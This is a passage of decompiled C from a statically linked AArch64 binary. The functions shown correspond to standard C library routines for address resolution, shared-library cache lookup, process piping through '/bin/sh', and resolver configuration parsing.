              if (*(char *)((long)puVar33 + 0x1e) != '\0') goto LAB_0044a288;
            }
            else {
              if (((byte)puVar33[2] >> 1 & 1) == 0) {
                uVar23 = puVar33[1];
              }
              local_580._4_4_ = uVar23;
              local_580._0_4_ = *puVar33;
              local_580._8_4_ = uVar46;
              local_580._13_3_ = local_4f0._13_3_;
              local_580[0xc] = 1;
            }
            goto LAB_00449b98;
          }
          puVar33 = &DAT_004e1de8;
          ppcVar44 = &local_a90;
LAB_0044a2d4:
          uStack_988 = 0x400;
          local_580 = local_4f0;
          local_570 = local_4f0;
          auStack_560 = local_4f0;
          local_550 = local_4f0;
          local_540 = local_4f0;
          local_530 = local_4f0;
          auStack_520 = local_4f0;
          local_510 = local_4f0;
          local_500 = local_4f0;
          if (*(char *)((long)puVar33 + 0x1e) != '\0') {
            uVar29 = 0;
            do {
              puVar28 = puVar33 + 5;
              if (((((byte)puVar33[7] & 1) == 0) && ((param_3[2] == 0 || (param_3[2] == *puVar28))))
                 && ((param_3[3] == 0 ||
                     ((((byte)puVar33[7] >> 1 & 1) != 0 || (param_3[3] == puVar33[6])))))) {
                iVar17 = FUN_00447ea4(*ppcVar44,puVar28,param_3,local_580 + uVar29 * 0x10,&local_990
                                     );
                uVar46 = (uint)uVar29;
                if (iVar17 == 0) {
                  uVar46 = uVar46 + 1;
                }
                uVar29 = (ulong)uVar46;
              }
              pcVar1 = (char *)((long)puVar33 + 0x32);
              puVar33 = puVar28;
            } while (*pcVar1 != '\0');
            if ((local_580 & (undefined1  [16])0x100000000) != (undefined1  [16])0x0)
            goto LAB_00449b98;
          }
          iVar17 = -8;
LAB_0044a368:
          if (local_990 != auStack_980) {
            FUN_0043a32c();
          }
        }
        else {
          ppcVar44 = &local_a90;
joined_r0x00449a34:
          puVar33 = &DAT_004e1dfc;
          local_570 = local_580;
          auStack_560 = local_580;
          local_550 = local_580;
          local_540 = local_580;
          local_530 = local_580;
          auStack_520 = local_580;
          local_510 = local_580;
          local_500 = local_580;
          local_4f0 = local_580;
          if (uVar46 != 0) goto LAB_00449a68;
joined_r0x00449a40:
          if (uVar23 != 0) {
            do {
              if ((((byte)puVar33[2] >> 1 & 1) != 0) || (puVar33[1] == uVar23)) goto LAB_00449b40;
              pcVar1 = (char *)((long)puVar33 + 0x1e);
              puVar33 = puVar33 + 5;
              if (*pcVar1 == '\0') goto LAB_00449a94;
            } while (uVar46 == 0);
LAB_00449a68:
            while (uStack_988 = 0x400, uVar46 != *puVar33) {
              if (*(char *)((long)puVar33 + 0x1e) == '\0') {
                iVar17 = -7;
                goto LAB_00449aa4;
              }
              if (puVar33[5] == uVar46) {
                puVar33 = puVar33 + 5;
                break;
              }
              pcVar1 = (char *)((long)puVar33 + 0x32);
              puVar33 = puVar33 + 10;
              if (*pcVar1 == '\0') goto LAB_00449a94;
            }
            goto joined_r0x00449a40;
          }
LAB_00449b40:
          uStack_988 = 0x400;
          if (ppcVar44 == (char **)0x0) {
            uVar46 = 0;
            goto LAB_00449b6c;
          }
          if ((puVar33[2] & 1) == 0) {
            uVar46 = *(uint *)(ppcVar44 + 1);
            if (-1 < (int)uVar46) goto LAB_00449b60;
            if (*(char *)((long)puVar33 + 10) == '\0') goto LAB_0044a2d4;
            iVar17 = FUN_00447ea4(*ppcVar44,puVar33,param_3,local_580,&local_990);
            if (iVar17 == 0) goto LAB_00449b98;
            iVar17 = -iVar17;
            goto LAB_0044a368;
          }
          iVar17 = -8;
        }
      }
LAB_00449aa4:
      FUN_0047d700(local_aa8);
    }
    else {
      uVar46 = *param_3;
      if ((uVar46 < 0x800) && ((uVar46 & 2) == 0 || param_1 != (long *)0x0)) {
        uVar23 = param_3[1];
        bVar15 = (uVar23 & 0xfffffffd) != 0;
        bVar39 = bVar15 && uVar23 != 10;
        if (!bVar15 || uVar23 == 10) {
          local_aba = 0;
          local_ab9 = 0;
          local_aa8 = (undefined2 *)0x0;
          local_aa0 = 0;
          if ((uVar46 >> 5 & 1) != 0) goto LAB_0044a11c;
          goto LAB_004499e0;
        }
        iVar17 = -6;
      }
      else {
        iVar17 = -1;
      }
    }
  }
LAB_00449ac0:
  lVar47 = local_68 - *(long *)PTR_DAT_0051fb38;
  if (lVar47 == 0) {
    return iVar17;
  }
LAB_0044b4c0:
  FUN_00446880(PTR_DAT_0051fb38,0,lVar47);
LAB_00449a94:
  uStack_988 = 0x400;
  iVar17 = (uVar46 != 0) - 8;
  goto LAB_00449aa4;
  while( true ) {
    uVar27 = uVar38 >> 1;
    if (0 < iVar19) {
      puVar41 = puVar2 + 0xc;
      uVar27 = uVar38 - 1 >> 1;
    }
joined_r0x0044a49c:
    uVar38 = uVar27;
    if (uVar27 == 0) break;
LAB_0044a4b0:
    puVar2 = puVar41 + ((uVar38 & 0xfffffffffffffffe) + (uVar38 >> 1)) * 4;
    iVar19 = FUN_0043bcc0(local_a10 + 8,puVar2 + 4,0x10);
    if (iVar19 == 0) {
      if (puVar2 != (undefined2 *)0x0) {
        *(undefined2 *)((long)plVar31 + 0x1e) = *puVar2;
        *(int *)(plVar31 + 4) = *(int *)(puVar2 + 2);
      }
      break;
    }
  }
LAB_0044a438:
  if (bVar15 && iVar17 == 10) {
    if ((((int)plVar31[1] != 0) || (*(int *)((long)plVar31 + 0xc) != 0)) ||
       ((int)plVar31[2] != -0x10000)) {
      lVar47 = local_68 - *(long *)PTR_DAT_0051fb38;
      if (lVar47 == 0) {
        FUN_00460a80("IN6_IS_ADDR_V4MAPPED (sin6->sin6_addr.s6_addr32)","getaddrinfo.c",0x9e6,
                     "getaddrinfo");
      }
      goto LAB_0044b4c0;
    }
    *(undefined2 *)plVar31 = 2;
    iVar17 = 10;
    *(int *)((long)plVar31 + 4) = *(int *)((long)plVar31 + 0x14);
    *(undefined1 *)((long)plVar31 + 0x1c) = 0x10;
  }
LAB_00449f74:
  lVar43 = *(long *)(lVar47 + 0x20);
  if (lVar43 == 0) goto LAB_0044a020;
  while (lVar42 == 0) {
    *(undefined8 *)(lVar47 + 0x20) = 0;
    lVar14 = *(long *)(lVar47 + 0x28);
    lVar42 = lVar43;
    lVar43 = lVar47;
    plVar34 = plVar31;
    while( true ) {
      lVar47 = lVar14;
      if (lVar47 == 0) {
        if (iVar18 != -1) {
          FUN_00443e60(iVar18);
        }
        goto LAB_0044a054;
      }
      lVar37 = lVar37 + 1;
      *(int *)((long)plVar34 + 0x54) = -1;
      plVar31 = plVar34 + 6;
      plVar34[5] = lVar47;
      iVar19 = *(int *)(lVar43 + 0x10);
      iVar3 = *(int *)(lVar47 + 0x10);
      plVar24[lVar37] = lVar37;
      if ((iVar19 != iVar3) ||
         (iVar19 = FUN_0043bcc0(*(undefined8 *)(lVar43 + 0x18),*(undefined8 *)(lVar47 + 0x18),iVar19
                               ), iVar19 != 0)) goto LAB_00449ed0;
      uVar7 = *(undefined1 *)((long)plVar34 + 0x1c);
      thunk_FUN_00400290(plVar31,plVar34);
      *(undefined1 *)((long)plVar34 + 0x4c) = uVar7;
      *(undefined1 *)((long)plVar34 + 0x4d) = *(undefined1 *)((long)plVar34 + 0x1d);
      *(undefined2 *)((long)plVar34 + 0x4e) = *(undefined2 *)((long)plVar34 + 0x1e);
      *(int *)(plVar34 + 10) = (int)plVar34[4];
      lVar43 = *(long *)(lVar47 + 0x20);
      if (lVar43 != 0) break;
LAB_0044a020:
      lVar14 = *(long *)(lVar47 + 0x28);
      lVar43 = lVar47;
      plVar34 = plVar31;
    }
  }
  lVar47 = local_68 - *(long *)PTR_DAT_0051fb38;
  if (lVar47 == 0) {
    FUN_00460a80("canonname == NULL","getaddrinfo.c",0x9fd,"getaddrinfo");
  }
  goto LAB_0044b4c0;
}

// ---- FUN_0044f704 @ 0044f704 ----

void FUN_0044f704(long param_1,undefined8 param_2)

{
  long lVar1;
  long lVar2;
  ulong uVar3;
  long lVar4;
  ulong uVar5;
  
  lVar1 = FUN_0044f4a0(param_2);
  if (lVar1 == 0) {
    FUN_0043c580(param_2);
    return;
  }
  lVar2 = FUN_0043ea80(param_2);
  if (*(long *)(param_1 + 0x390) == 0) {
    if (**(char **)(param_1 + 8) != '\0') {
      FUN_00460a80("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-load.c",0x188,
                   "expand_dynamic_string_token");
    }
    lVar4 = FUN_00452760();
    *(long *)(param_1 + 0x390) = lVar4;
    if (0xfffffffffffffffd < lVar4 - 1U) goto LAB_0044f7f0;
  }
  else if (*(long *)(param_1 + 0x390) == -1) {
LAB_0044f7f0:
    uVar3 = 0;
    goto LAB_0044f774;
  }
  uVar3 = FUN_0043ea80();
LAB_0044f774:
  uVar5 = *(ulong *)PTR_DAT_0051fba0;
  if (uVar5 < 0x15) {
    uVar5 = 0x15;
  }
  if (uVar5 < uVar3) {
    uVar5 = uVar3;
  }
  lVar1 = FUN_00439ba0(lVar2 + 1 + (uVar5 - 4) * lVar1);
  if (lVar1 != 0) {
    FUN_0044f580(param_1,param_2,lVar1);
    return;
  }
  return;
}

// ---- FUN_004550e0 @ 004550e0 ----
undefined8 FUN_004550e0(void)

{
  byte *pbVar1;
  byte *pbVar2;
  long lVar3;
  undefined1 *puVar4;
  undefined *puVar5;
  undefined1 *puVar6;
  long lVar8;
  long lVar9;
  ulong uVar10;
  undefined8 uVar11;
  byte *pbVar12;
  undefined1 auVar13 [16];
  undefined1 auVar14 [16];
  undefined1 auStack_40 [16];
  undefined1 *puVar7;
  
  puVar5 = PTR_DAT_0051fbc0;
  puVar6 = auStack_40;
  puVar7 = auStack_40;
  if ((*(uint *)PTR_DAT_0051fbc0 & 1) != 0) {
    FUN_004531c8(" search cache=%s\n","/etc/ld.so.cache");
  }
  if (DAT_005345c8 == (byte *)0x0) {
    pbVar12 = (byte *)FUN_00452100("/etc/ld.so.cache",&DAT_005345d0,1);
    if (pbVar12 != (byte *)0xffffffffffffffff) {
      if (0x30 < DAT_005345d0) {
        auVar14[0] = *pbVar12 ^ DAT_004e1550;
        auVar14[1] = pbVar12[1] ^ UNK_004e1551;
        auVar14[2] = pbVar12[2] ^ UNK_004e1552;
        auVar14[3] = pbVar12[3] ^ UNK_004e1553;
        auVar14[4] = pbVar12[4] ^ UNK_004e1554;
        auVar14[5] = pbVar12[5] ^ UNK_004e1555;
        auVar14[6] = pbVar12[6] ^ UNK_004e1556;
        auVar14[7] = pbVar12[7] ^ UNK_004e1557;
        auVar14[8] = pbVar12[8] ^ UNK_004e1558;
        auVar14[9] = pbVar12[9] ^ UNK_004e1559;
        auVar14[10] = pbVar12[10] ^ UNK_004e155a;
        auVar14[0xb] = pbVar12[0xb] ^ UNK_004e155b;
        auVar14[0xc] = pbVar12[0xc] ^ UNK_004e155c;
        auVar14[0xd] = pbVar12[0xd] ^ UNK_004e155d;
        auVar14[0xe] = pbVar12[0xe] ^ UNK_004e155e;
        auVar14[0xf] = pbVar12[0xf] ^ UNK_004e155f;
        auVar14 = NEON_umaxp(auVar14,auVar14,4);
        if (((auVar14._0_8_ != 0) || (*(int *)(pbVar12 + 0x10) != 0x312e3165)) ||
           (DAT_005345d0 / 0x18 - 2 < (ulong)*(uint *)(pbVar12 + 0x14))) goto LAB_00455210;
        pbVar1 = pbVar12;
        if ((pbVar12[0x1c] != 0) && ((pbVar12[0x1c] & 3) != 2)) {
          FUN_00444ec0();
          DAT_005345c8 = (byte *)0xffffffffffffffff;
          DAT_005345d8 = (byte *)0xffffffffffffffff;
          return 0;
        }
        goto LAB_00455120;
      }
      if (0x10 < DAT_005345d0) {
LAB_00455210:
        if (((*(long *)pbVar12 == 0x2e312d6f732e646c) && (*(short *)(pbVar12 + 8) == 0x2e37)) &&
           ((pbVar12[10] == 0x30 && ((ulong)*(uint *)(pbVar12 + 0xc) <= (DAT_005345d0 - 0x10) / 0xc)
            ))) {
          uVar10 = (ulong)*(uint *)(pbVar12 + 0xc) * 0xc + 0x17 & 0xfffffffffffffff8;
          pbVar1 = pbVar12 + uVar10;
          if (uVar10 + 0x30 <= DAT_005345d0) {
            pbVar2 = pbVar12 + uVar10;
            auVar13[0] = *pbVar2 ^ DAT_004e1550;
            auVar13[1] = pbVar2[1] ^ UNK_004e1551;
            auVar13[2] = pbVar2[2] ^ UNK_004e1552;
            auVar13[3] = pbVar2[3] ^ UNK_004e1553;
            auVar13[4] = pbVar2[4] ^ UNK_004e1554;
            auVar13[5] = pbVar2[5] ^ UNK_004e1555;
            auVar13[6] = pbVar2[6] ^ UNK_004e1556;
            auVar13[7] = pbVar2[7] ^ UNK_004e1557;
            auVar13[8] = pbVar2[8] ^ UNK_004e1558;
            auVar13[9] = pbVar2[9] ^ UNK_004e1559;
            auVar13[10] = pbVar2[10] ^ UNK_004e155a;
            auVar13[0xb] = pbVar2[0xb] ^ UNK_004e155b;
            auVar13[0xc] = pbVar2[0xc] ^ UNK_004e155c;
            auVar13[0xd] = pbVar2[0xd] ^ UNK_004e155d;
            auVar13[0xe] = pbVar2[0xe] ^ UNK_004e155e;
            auVar13[0xf] = pbVar2[0xf] ^ UNK_004e155f;
            auVar14 = NEON_umaxp(auVar13,auVar13,4);
            if ((auVar14._0_8_ == 0) && (*(int *)(pbVar1 + 0x10) == 0x312e3165)) {
              if ((pbVar1[0x1c] != 0) && ((pbVar1[0x1c] & 3) != 2)) {
                DAT_005345c8 = (byte *)0xffffffffffffffff;
                DAT_005345d8 = (byte *)0xffffffffffffffff;
                FUN_00444ec0(pbVar12);
                if (DAT_005345c8 == (byte *)0x0) {
                  FUN_00460a80("cache != NULL","dl-cache.c",0x1c9,"_dl_load_cache_lookup");
                }
                goto LAB_00455118;
              }
              goto LAB_00455120;
            }
          }
          DAT_005345d8 = (byte *)0xffffffffffffffff;
          pbVar1 = DAT_005345d8;
          goto LAB_00455120;
        }
      }
      FUN_00444ec0(pbVar12);
    }
    DAT_005345c8 = (byte *)0xffffffffffffffff;
  }
  else {
LAB_00455118:
    pbVar12 = DAT_005345c8;
    pbVar1 = DAT_005345d8;
    if (DAT_005345c8 == (byte *)0xffffffffffffffff) {
      return 0;
    }
LAB_00455120:
    DAT_005345d8 = pbVar1;
    DAT_005345c8 = pbVar12;
    if (DAT_005345d8 == (byte *)0xffffffffffffffff) {
      lVar8 = (ulong)*(uint *)(DAT_005345c8 + 0xc) * 0xc + 0x10;
      lVar8 = FUN_00454f80(DAT_005345c8 + lVar8,(int)DAT_005345d0 - (int)lVar8,DAT_005345c8 + 0x10,
                           (ulong)*(uint *)(DAT_005345c8 + 0xc),0xc);
    }
    else {
      lVar8 = FUN_00454f80(DAT_005345d8,DAT_005345d0,DAT_005345d8 + 0x30,
                           *(undefined4 *)(DAT_005345d8 + 0x14),0x18);
    }
    if ((*(uint *)puVar5 & 1) == 0) {
      if (lVar8 != 0) {
LAB_00455150:
        lVar9 = thunk_FUN_00400290(lVar8);
        puVar4 = auStack_40;
        while (puVar7 != auStack_40 + -(lVar9 + 0x10U & 0xffffffffffff0000)) {
          puVar6 = puVar4 + -0x10000;
          *(undefined8 *)(puVar4 + -0xfc00) = 0;
          puVar7 = puVar4 + -0x10000;
          puVar4 = puVar4 + -0x10000;
        }
        uVar10 = lVar9 + 0x10U & 0xfff0;
        lVar3 = -uVar10;
        *(undefined8 *)(puVar6 + lVar3) = 0;
        if (0x3ff < uVar10) {
          *(undefined8 *)(puVar6 + lVar3 + 0x400) = 0;
        }
        thunk_FUN_00400290(puVar6 + lVar3 + 0x10,lVar8,lVar9 + 1);
        uVar11 = FUN_0043c580();
        return uVar11;
      }
    }
    else if (lVar8 != 0) {
      FUN_004531c8("  trying file=%s\n");
      goto LAB_00455150;
    }
  }
  return 0;
}

// ---- FUN_004566c0 @ 004566c0 ----

void FUN_004566c0(undefined8 param_1,int param_2)

{
  code *pcVar1;
  int iVar2;
  char *pcVar3;
  undefined8 uVar4;
  long lVar5;
  undefined1 auStack_80 [16];
  uint local_70;
  long local_60;
  
  iVar2 = FUN_00443ea0(param_1,1);
  if ((iVar2 == -1) && (lVar5 = tpidr_el0, *(int *)(lVar5 + 0x50) == 9)) {
    if (param_2 == 0x8000) {
      pcVar3 = "/dev/null";
      lVar5 = 0x103;
    }
    else {
      lVar5 = 0x107;
      pcVar3 = "/dev/full";
    }
    uVar4 = FUN_004440e0(pcVar3,param_2,0);
    if (((((int)param_1 != (int)uVar4) || (iVar2 = FUN_00443800(uVar4,auStack_80), iVar2 != 0)) ||
        ((local_70 & 0xf000) != 0x2000)) || (local_60 != lVar5)) {
      pcVar1 = (code *)SoftwareBreakpoint(1000,0x45674c);
      (*pcVar1)();
    }
  }
  return;
}

// ---- FUN_00474c20 @ 00474c20 ----

void FUN_00474c20(void)

{
  int iVar1;
  
  if (*PTR_DAT_0051fb58 == '\0') {
    if (DAT_005348bc == 0) {
      DAT_005348c0 = 0;
      iVar1 = FUN_004b09a0(0);
      if (iVar1 < 2) {
        return;
      }
      FUN_00431204(&DAT_005348b8);
      return;
    }
  }
  else if (DAT_005348bc == 0) {
    DAT_005348b8 = 0;
    DAT_005348c0 = 0;
    return;
  }
  DAT_005348bc = DAT_005348bc + -1;
  return;
}

// ---- FUN_00474cc8 @ 00474cc8 ----

void FUN_00474cc8(uint *param_1,undefined8 param_2,char *param_3)

{
  uint uVar1;
  long lVar2;
  bool bVar3;
  ulong uVar4;
  undefined *puVar5;
  uint *puVar6;
  char cVar7;
  int iVar8;
  uint uVar9;
  int iVar10;
  uint uVar11;
  long lVar12;
  uint uVar13;
  code *local_108;
  undefined8 uStack_100;
  uint auStack_e8 [2];
  undefined *local_e0;
  undefined *local_d8;
  undefined *local_d0;
  undefined8 local_c8;
  undefined8 uStack_c0;
  undefined1 auStack_b8 [80];
  long local_68;
  
  local_68 = *(long *)PTR_DAT_0051fb38;
  uVar9 = 0;
  cVar7 = *param_3;
  if (cVar7 == '\0') {
LAB_00474d28:
    lVar2 = tpidr_el0;
    *(undefined4 *)(lVar2 + 0x50) = 0x16;
  }
  else {
    uVar13 = 0;
    bVar3 = false;
    do {
      if (cVar7 == 'r') {
        uVar13 = 1;
      }
      else if (cVar7 == 'w') {
        uVar9 = 1;
      }
      else {
        if (cVar7 != 'e') goto LAB_00474d28;
        bVar3 = true;
      }
      param_3 = param_3 + 1;
      cVar7 = *param_3;
    } while (cVar7 != '\0');
    if (uVar13 == uVar9) goto LAB_00474d28;
    if (param_1[0x1c] == 0xffffffff) {
      iVar8 = FUN_0047b640(auStack_e8,0x80000);
      if (-1 < iVar8) {
        uVar9 = 4;
        if (uVar13 != 0) {
          uVar9 = 8;
        }
        uVar1 = uVar13 ^ 1;
        FUN_0047acd0();
        uVar4 = (ulong)uVar13;
        uVar11 = auStack_e8[uVar4];
        if (uVar11 == uVar13) {
          uVar11 = FUN_00443760(uVar4,0x406,0);
          if (-1 < (int)uVar11) {
            FUN_00443e00(auStack_e8[uVar4]);
            auStack_e8[uVar4] = uVar11;
            goto LAB_00474df4;
          }
        }
        else {
LAB_00474df4:
          iVar8 = FUN_0047ab00(auStack_b8,uVar11,(ulong)uVar13);
          if (iVar8 == 0) {
            local_108 = FUN_00474ae0;
            uStack_100 = 0;
            FUN_00430fa0();
            puVar5 = PTR_DAT_0051fb58;
            lVar2 = tpidr_el0;
            lVar12 = lVar2 + -0x720;
            puVar6 = DAT_005348c8;
            if ((*PTR_DAT_0051fb58 == '\0') || (DAT_005348c0 != 0)) {
              if (lVar12 == DAT_005348c0) {
                DAT_005348bc = DAT_005348bc + 1;
                lVar12 = DAT_005348c0;
              }
              else {
                iVar8 = FUN_004b0730(0,1);
                puVar6 = DAT_005348c8;
                if (iVar8 != 0) {
                  FUN_00431100(&DAT_005348b8);
                  puVar6 = DAT_005348c8;
                }
              }
            }
            else {
              DAT_005348b8 = 1;
            }
            for (; DAT_005348c0 = lVar12, puVar6 != (uint *)0x0; puVar6 = *(uint **)(puVar6 + 0x3a))
            {
              if ((uVar13 != puVar6[0x1c]) && (iVar8 = FUN_0047aa60(auStack_b8), iVar8 != 0))
              goto LAB_00474f94;
              lVar12 = DAT_005348c0;
            }
            local_e0 = &DAT_004d8fc0;
            local_d8 = &DAT_004d8fc8;
            local_d0 = &DAT_004d8fd0;
            uStack_c0 = 0;
            local_c8 = param_2;
            iVar8 = FUN_00442380(param_1 + 0x38,"/bin/sh",auStack_b8,0,&local_e0,
                                 *(undefined8 *)PTR_DAT_0051fc60);
            if (iVar8 == 0) {
              FUN_00443e00(auStack_e8[uVar13]);
              if (!bVar3) {
                FUN_00443760(auStack_e8[uVar1],2,0);
                iVar8 = 0;
              }
              param_1[0x1c] = auStack_e8[uVar1];
              puVar6 = param_1;
              *(uint **)(param_1 + 0x3a) = DAT_005348c8;
              DAT_005348c8 = puVar6;
            }
LAB_00474f94:
            if (*puVar5 == '\0') {
              if (DAT_005348bc != 0) goto LAB_0047501c;
              DAT_005348c0 = 0;
              iVar10 = FUN_004b09a0();
              if (1 < iVar10) {
                FUN_00431204(&DAT_005348b8);
              }
            }
            else if (DAT_005348bc == 0) {
              DAT_005348c0 = 0;
              DAT_005348b8 = 0;
            }
            else {
LAB_0047501c:
              DAT_005348bc = DAT_005348bc + -1;
            }
            FUN_00431028(&local_108);
            FUN_0047abc0(auStack_b8);
            if (iVar8 == 0) {
              *param_1 = *param_1 & 0xfffffff3 | uVar9;
              goto LAB_00474d40;
            }
            *(int *)(lVar2 + 0x50) = iVar8;
          }
        }
        FUN_00443e00(auStack_e8[(int)uVar13]);
        FUN_00443e00(auStack_e8[uVar1]);
      }
    }
  }
  param_1 = (uint *)0x0;
LAB_00474d40:
  if (local_68 - *(long *)PTR_DAT_0051fb38 == 0) {
    return;
  }
  FUN_00446880(param_1,PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_0047c780 @ 0047c780 ----

ulong FUN_0047c780(ulong param_1,long param_2)

{
  char *pcVar1;
  char *pcVar2;
  uint uVar3;
  char cVar4;
  ulong uVar5;
  uint *puVar6;
  long lVar7;
  ulong uVar8;
  ulong uVar9;
  char *local_88;
  undefined8 uStack_80;
  char *local_78;
  char *local_70;
  long local_68;
  
  uVar5 = FUN_00484980();
  if (((int)uVar5 == 0) || ((int)uVar5 == 1)) {
    return uVar5;
  }
  local_68 = *(long *)PTR_DAT_0051fb38;
  puVar6 = (uint *)FUN_0042a620("/proc/self/maps",&DAT_004dad78);
  if (puVar6 == (uint *)0x0) {
    lVar7 = tpidr_el0;
    uVar5 = (ulong)(3 - (*(int *)(lVar7 + 0x50) == 2 || *(int *)(lVar7 + 0x50) == 0xd));
  }
  else {
    uVar3 = *puVar6;
    uVar5 = param_1 + param_2;
    *puVar6 = uVar3 | 0x8000;
    local_88 = (char *)0x0;
    uStack_80 = 0;
    while( true ) {
      pcVar2 = local_70;
      if ((((((uVar3 >> 4 & 1) != 0) ||
            (lVar7 = FUN_004747a0(&local_88,&uStack_80,10,puVar6), pcVar2 = local_70, lVar7 < 1)) ||
           (uVar8 = FUN_0046d5c0(local_88,&local_78,0x10), pcVar2 = local_70, local_78 == local_88))
          || ((pcVar1 = local_78 + 1, cVar4 = *local_78, local_78 = pcVar1, cVar4 != '-' ||
              (uVar9 = FUN_0046d5c0(pcVar1,&local_70,0x10), pcVar2 = local_70, local_70 == local_78)
              ))) || (pcVar2 = local_70 + 1, *local_70 != ' ')) goto LAB_0047c928;
      if (uVar8 < uVar5 && param_1 < uVar9) break;
LAB_0047c920:
      local_70 = pcVar2;
      uVar3 = *puVar6;
    }
    pcVar2 = local_70 + 2;
    if ((local_70[1] == 'r') && (pcVar2 = local_70 + 3, local_70[2] == '-')) {
      if (param_1 < uVar8 || uVar9 < uVar5) {
        if (param_1 < uVar8) {
          lVar7 = param_2 - uVar5;
          param_2 = (uVar8 + param_2) - uVar9;
          if (uVar5 <= uVar9) {
            param_2 = uVar8 + lVar7;
          }
        }
        else {
          param_2 = (param_1 + param_2) - uVar9;
        }
        if (param_2 != 0) goto LAB_0047c920;
      }
      uVar5 = 0;
      local_70 = pcVar2;
      goto LAB_0047c930;
    }
LAB_0047c928:
    local_70 = pcVar2;
    uVar5 = (ulong)(param_2 != 0);
LAB_0047c930:
    FUN_00429f80(puVar6);
    FUN_0043a32c(local_88);
  }
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return uVar5;
}

// ---- FUN_0047cc20 @ 0047cc20 ----

void FUN_0047cc20(undefined8 param_1,long *param_2)

{
  int iVar1;
  undefined8 uVar2;
  long lVar3;
  long local_30;
  long local_28;
  
  local_28 = *(long *)PTR_DAT_0051fb38;
  lVar3 = DAT_005348e8;
  if (DAT_005348e8 == 0) {
    lVar3 = FUN_0048ffa0(&DAT_005348e8,FUN_0047ca08,FUN_0047c9e0,0);
    if (lVar3 != 0) goto LAB_0047cc60;
    lVar3 = FUN_0043c580(param_1);
    if (lVar3 != 0) {
      *param_2 = lVar3;
      uVar2 = 0;
      goto LAB_0047cc94;
    }
  }
  else {
LAB_0047cc60:
    local_30 = 0;
    iVar1 = (*(code *)(*(ulong *)(lVar3 + 0x10) ^ DAT_0051de88))(param_1,&local_30,0);
    if (iVar1 == 0) {
      *param_2 = local_30;
      uVar2 = 0;
      goto LAB_0047cc94;
    }
    if (iVar1 != -100) {
      uVar2 = 0xffffff97;
      goto LAB_0047cc94;
    }
  }
  uVar2 = 0xfffffff6;
LAB_0047cc94:
  if (local_28 - *(long *)PTR_DAT_0051fb38 == 0) {
    return;
  }
  FUN_00446880(uVar2,PTR_DAT_0051fb38,0,local_28 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_0047f2e0 @ 0047f2e0 ----
undefined8 FUN_0047f2e0(undefined8 *param_1,long param_2)

{
  byte *pbVar1;
  byte bVar2;
  char cVar3;
  bool bVar4;
  bool bVar5;
  bool bVar6;
  bool bVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  undefined4 uVar11;
  uint *puVar12;
  long lVar13;
  char *pcVar14;
  long lVar15;
  undefined1 *puVar16;
  undefined8 uVar17;
  undefined8 *puVar18;
  ulong uVar19;
  byte *pbVar20;
  ulong uVar21;
  undefined8 *puVar22;
  undefined4 *puVar23;
  char cVar24;
  uint uVar25;
  undefined8 *puVar26;
  byte *pbVar27;
  int local_270 [2];
  undefined8 local_268;
  undefined8 local_260;
  undefined8 uStack_258;
  char *local_250;
  long local_248;
  long lStack_240;
  undefined8 *local_238;
  undefined8 local_230 [3];
  char *local_218;
  long local_210;
  long lStack_208;
  undefined8 *local_200;
  undefined8 local_1f8 [6];
  long local_1c8;
  long lStack_1c0;
  long local_1b8;
  undefined1 auStack_1b0 [8];
  undefined8 *local_1a8;
  long local_1a0;
  undefined8 *local_198;
  long local_190;
  long local_188;
  long local_180;
  uint local_178;
  undefined8 local_174;
  undefined4 local_16c;
  undefined1 auStack_168 [255];
  undefined1 local_69;
  long local_68;
  
  local_68 = *(long *)PTR_DAT_0051fb38;
  FUN_0047e9a0(PTR_DAT_0051fb38,0);
  puVar12 = (uint *)FUN_0042a620("/etc/resolv.conf",&DAT_004dad78);
  if (puVar12 == (uint *)0x0) {
    lVar13 = tpidr_el0;
    if ((0x28 < *(uint *)(lVar13 + 0x50)) ||
       ((0x10000302006U >> ((ulong)*(uint *)(lVar13 + 0x50) & 0x3f) & 1) == 0)) {
      uVar17 = 0;
      goto LAB_0047fad0;
    }
  }
  local_250 = (char *)0x0;
  local_218 = (char *)0x0;
  local_1c8 = 0;
  lStack_1c0 = 0;
  local_248 = _DAT_004e1610;
  lStack_240 = _UNK_004e1618;
  local_1b8 = 0;
  local_210 = _DAT_004e1620;
  lStack_208 = _UNK_004e1628;
  if (param_1 == (undefined8 *)0x0) {
    local_174 = DAT_004e11c8;
    local_178 = 0x2c1;
  }
  else {
    local_174 = *param_1;
    local_178 = (uint)param_1[1] | 1;
  }
  local_268 = 0;
  local_16c = 1;
  local_238 = local_230;
  local_200 = local_1f8;
  lVar13 = FUN_0041ede0("LOCALDOMAIN");
  if (lVar13 == 0) {
    bVar4 = false;
LAB_0047f440:
    if (puVar12 != (uint *)0x0) {
      *puVar12 = *puVar12 | 0x8000;
      lVar13 = tpidr_el0;
LAB_0047f480:
      lVar15 = FUN_0046f000(&local_250,&local_268,puVar12);
      if (0 < lVar15) {
LAB_0047f498:
        pcVar14 = local_250;
        if (*local_250 == ';' || *local_250 == '#') goto LAB_0047f480;
        iVar8 = FUN_0043c664(local_250,"domain",6);
        if (iVar8 == 0) {
          if (pcVar14[6] != ' ' && pcVar14[6] != '\t') goto LAB_0047f658;
          if (!bVar4) {
            pcVar14 = pcVar14 + 6;
            do {
              pcVar14 = pcVar14 + 1;
              cVar24 = *pcVar14;
            } while (cVar24 == ' ' || cVar24 == '\t');
            if (cVar24 != '\0' && cVar24 != '\n') {
              pcVar14 = (char *)FUN_0043c580();
              if (pcVar14 == (char *)0x0) goto LAB_0047fa18;
              FUN_0043a32c(local_218);
              local_210 = 0;
              local_218 = pcVar14;
              if (lStack_208 != -1) {
                if (lStack_208 == 0) {
                  FUN_0047ef40(&local_210,pcVar14);
                }
                else {
                  local_210 = 1;
                  *local_200 = pcVar14;
                }
              }
              puVar16 = (undefined1 *)FUN_0048f4a0(pcVar14,&DAT_004dd858);
              if (puVar16 != (undefined1 *)0x0) goto code_r0x0047f548;
            }
          }
          goto LAB_0047f480;
        }
        iVar8 = FUN_0043c664(pcVar14,"search",6);
        if ((iVar8 == 0) &&
           (cVar24 = pcVar14[6], bVar6 = cVar24 == ' ' || cVar24 == '\t',
           cVar24 == ' ' || cVar24 == '\t')) {
          if (!bVar4) {
            pcVar14 = pcVar14 + 6;
            do {
              pcVar14 = pcVar14 + 1;
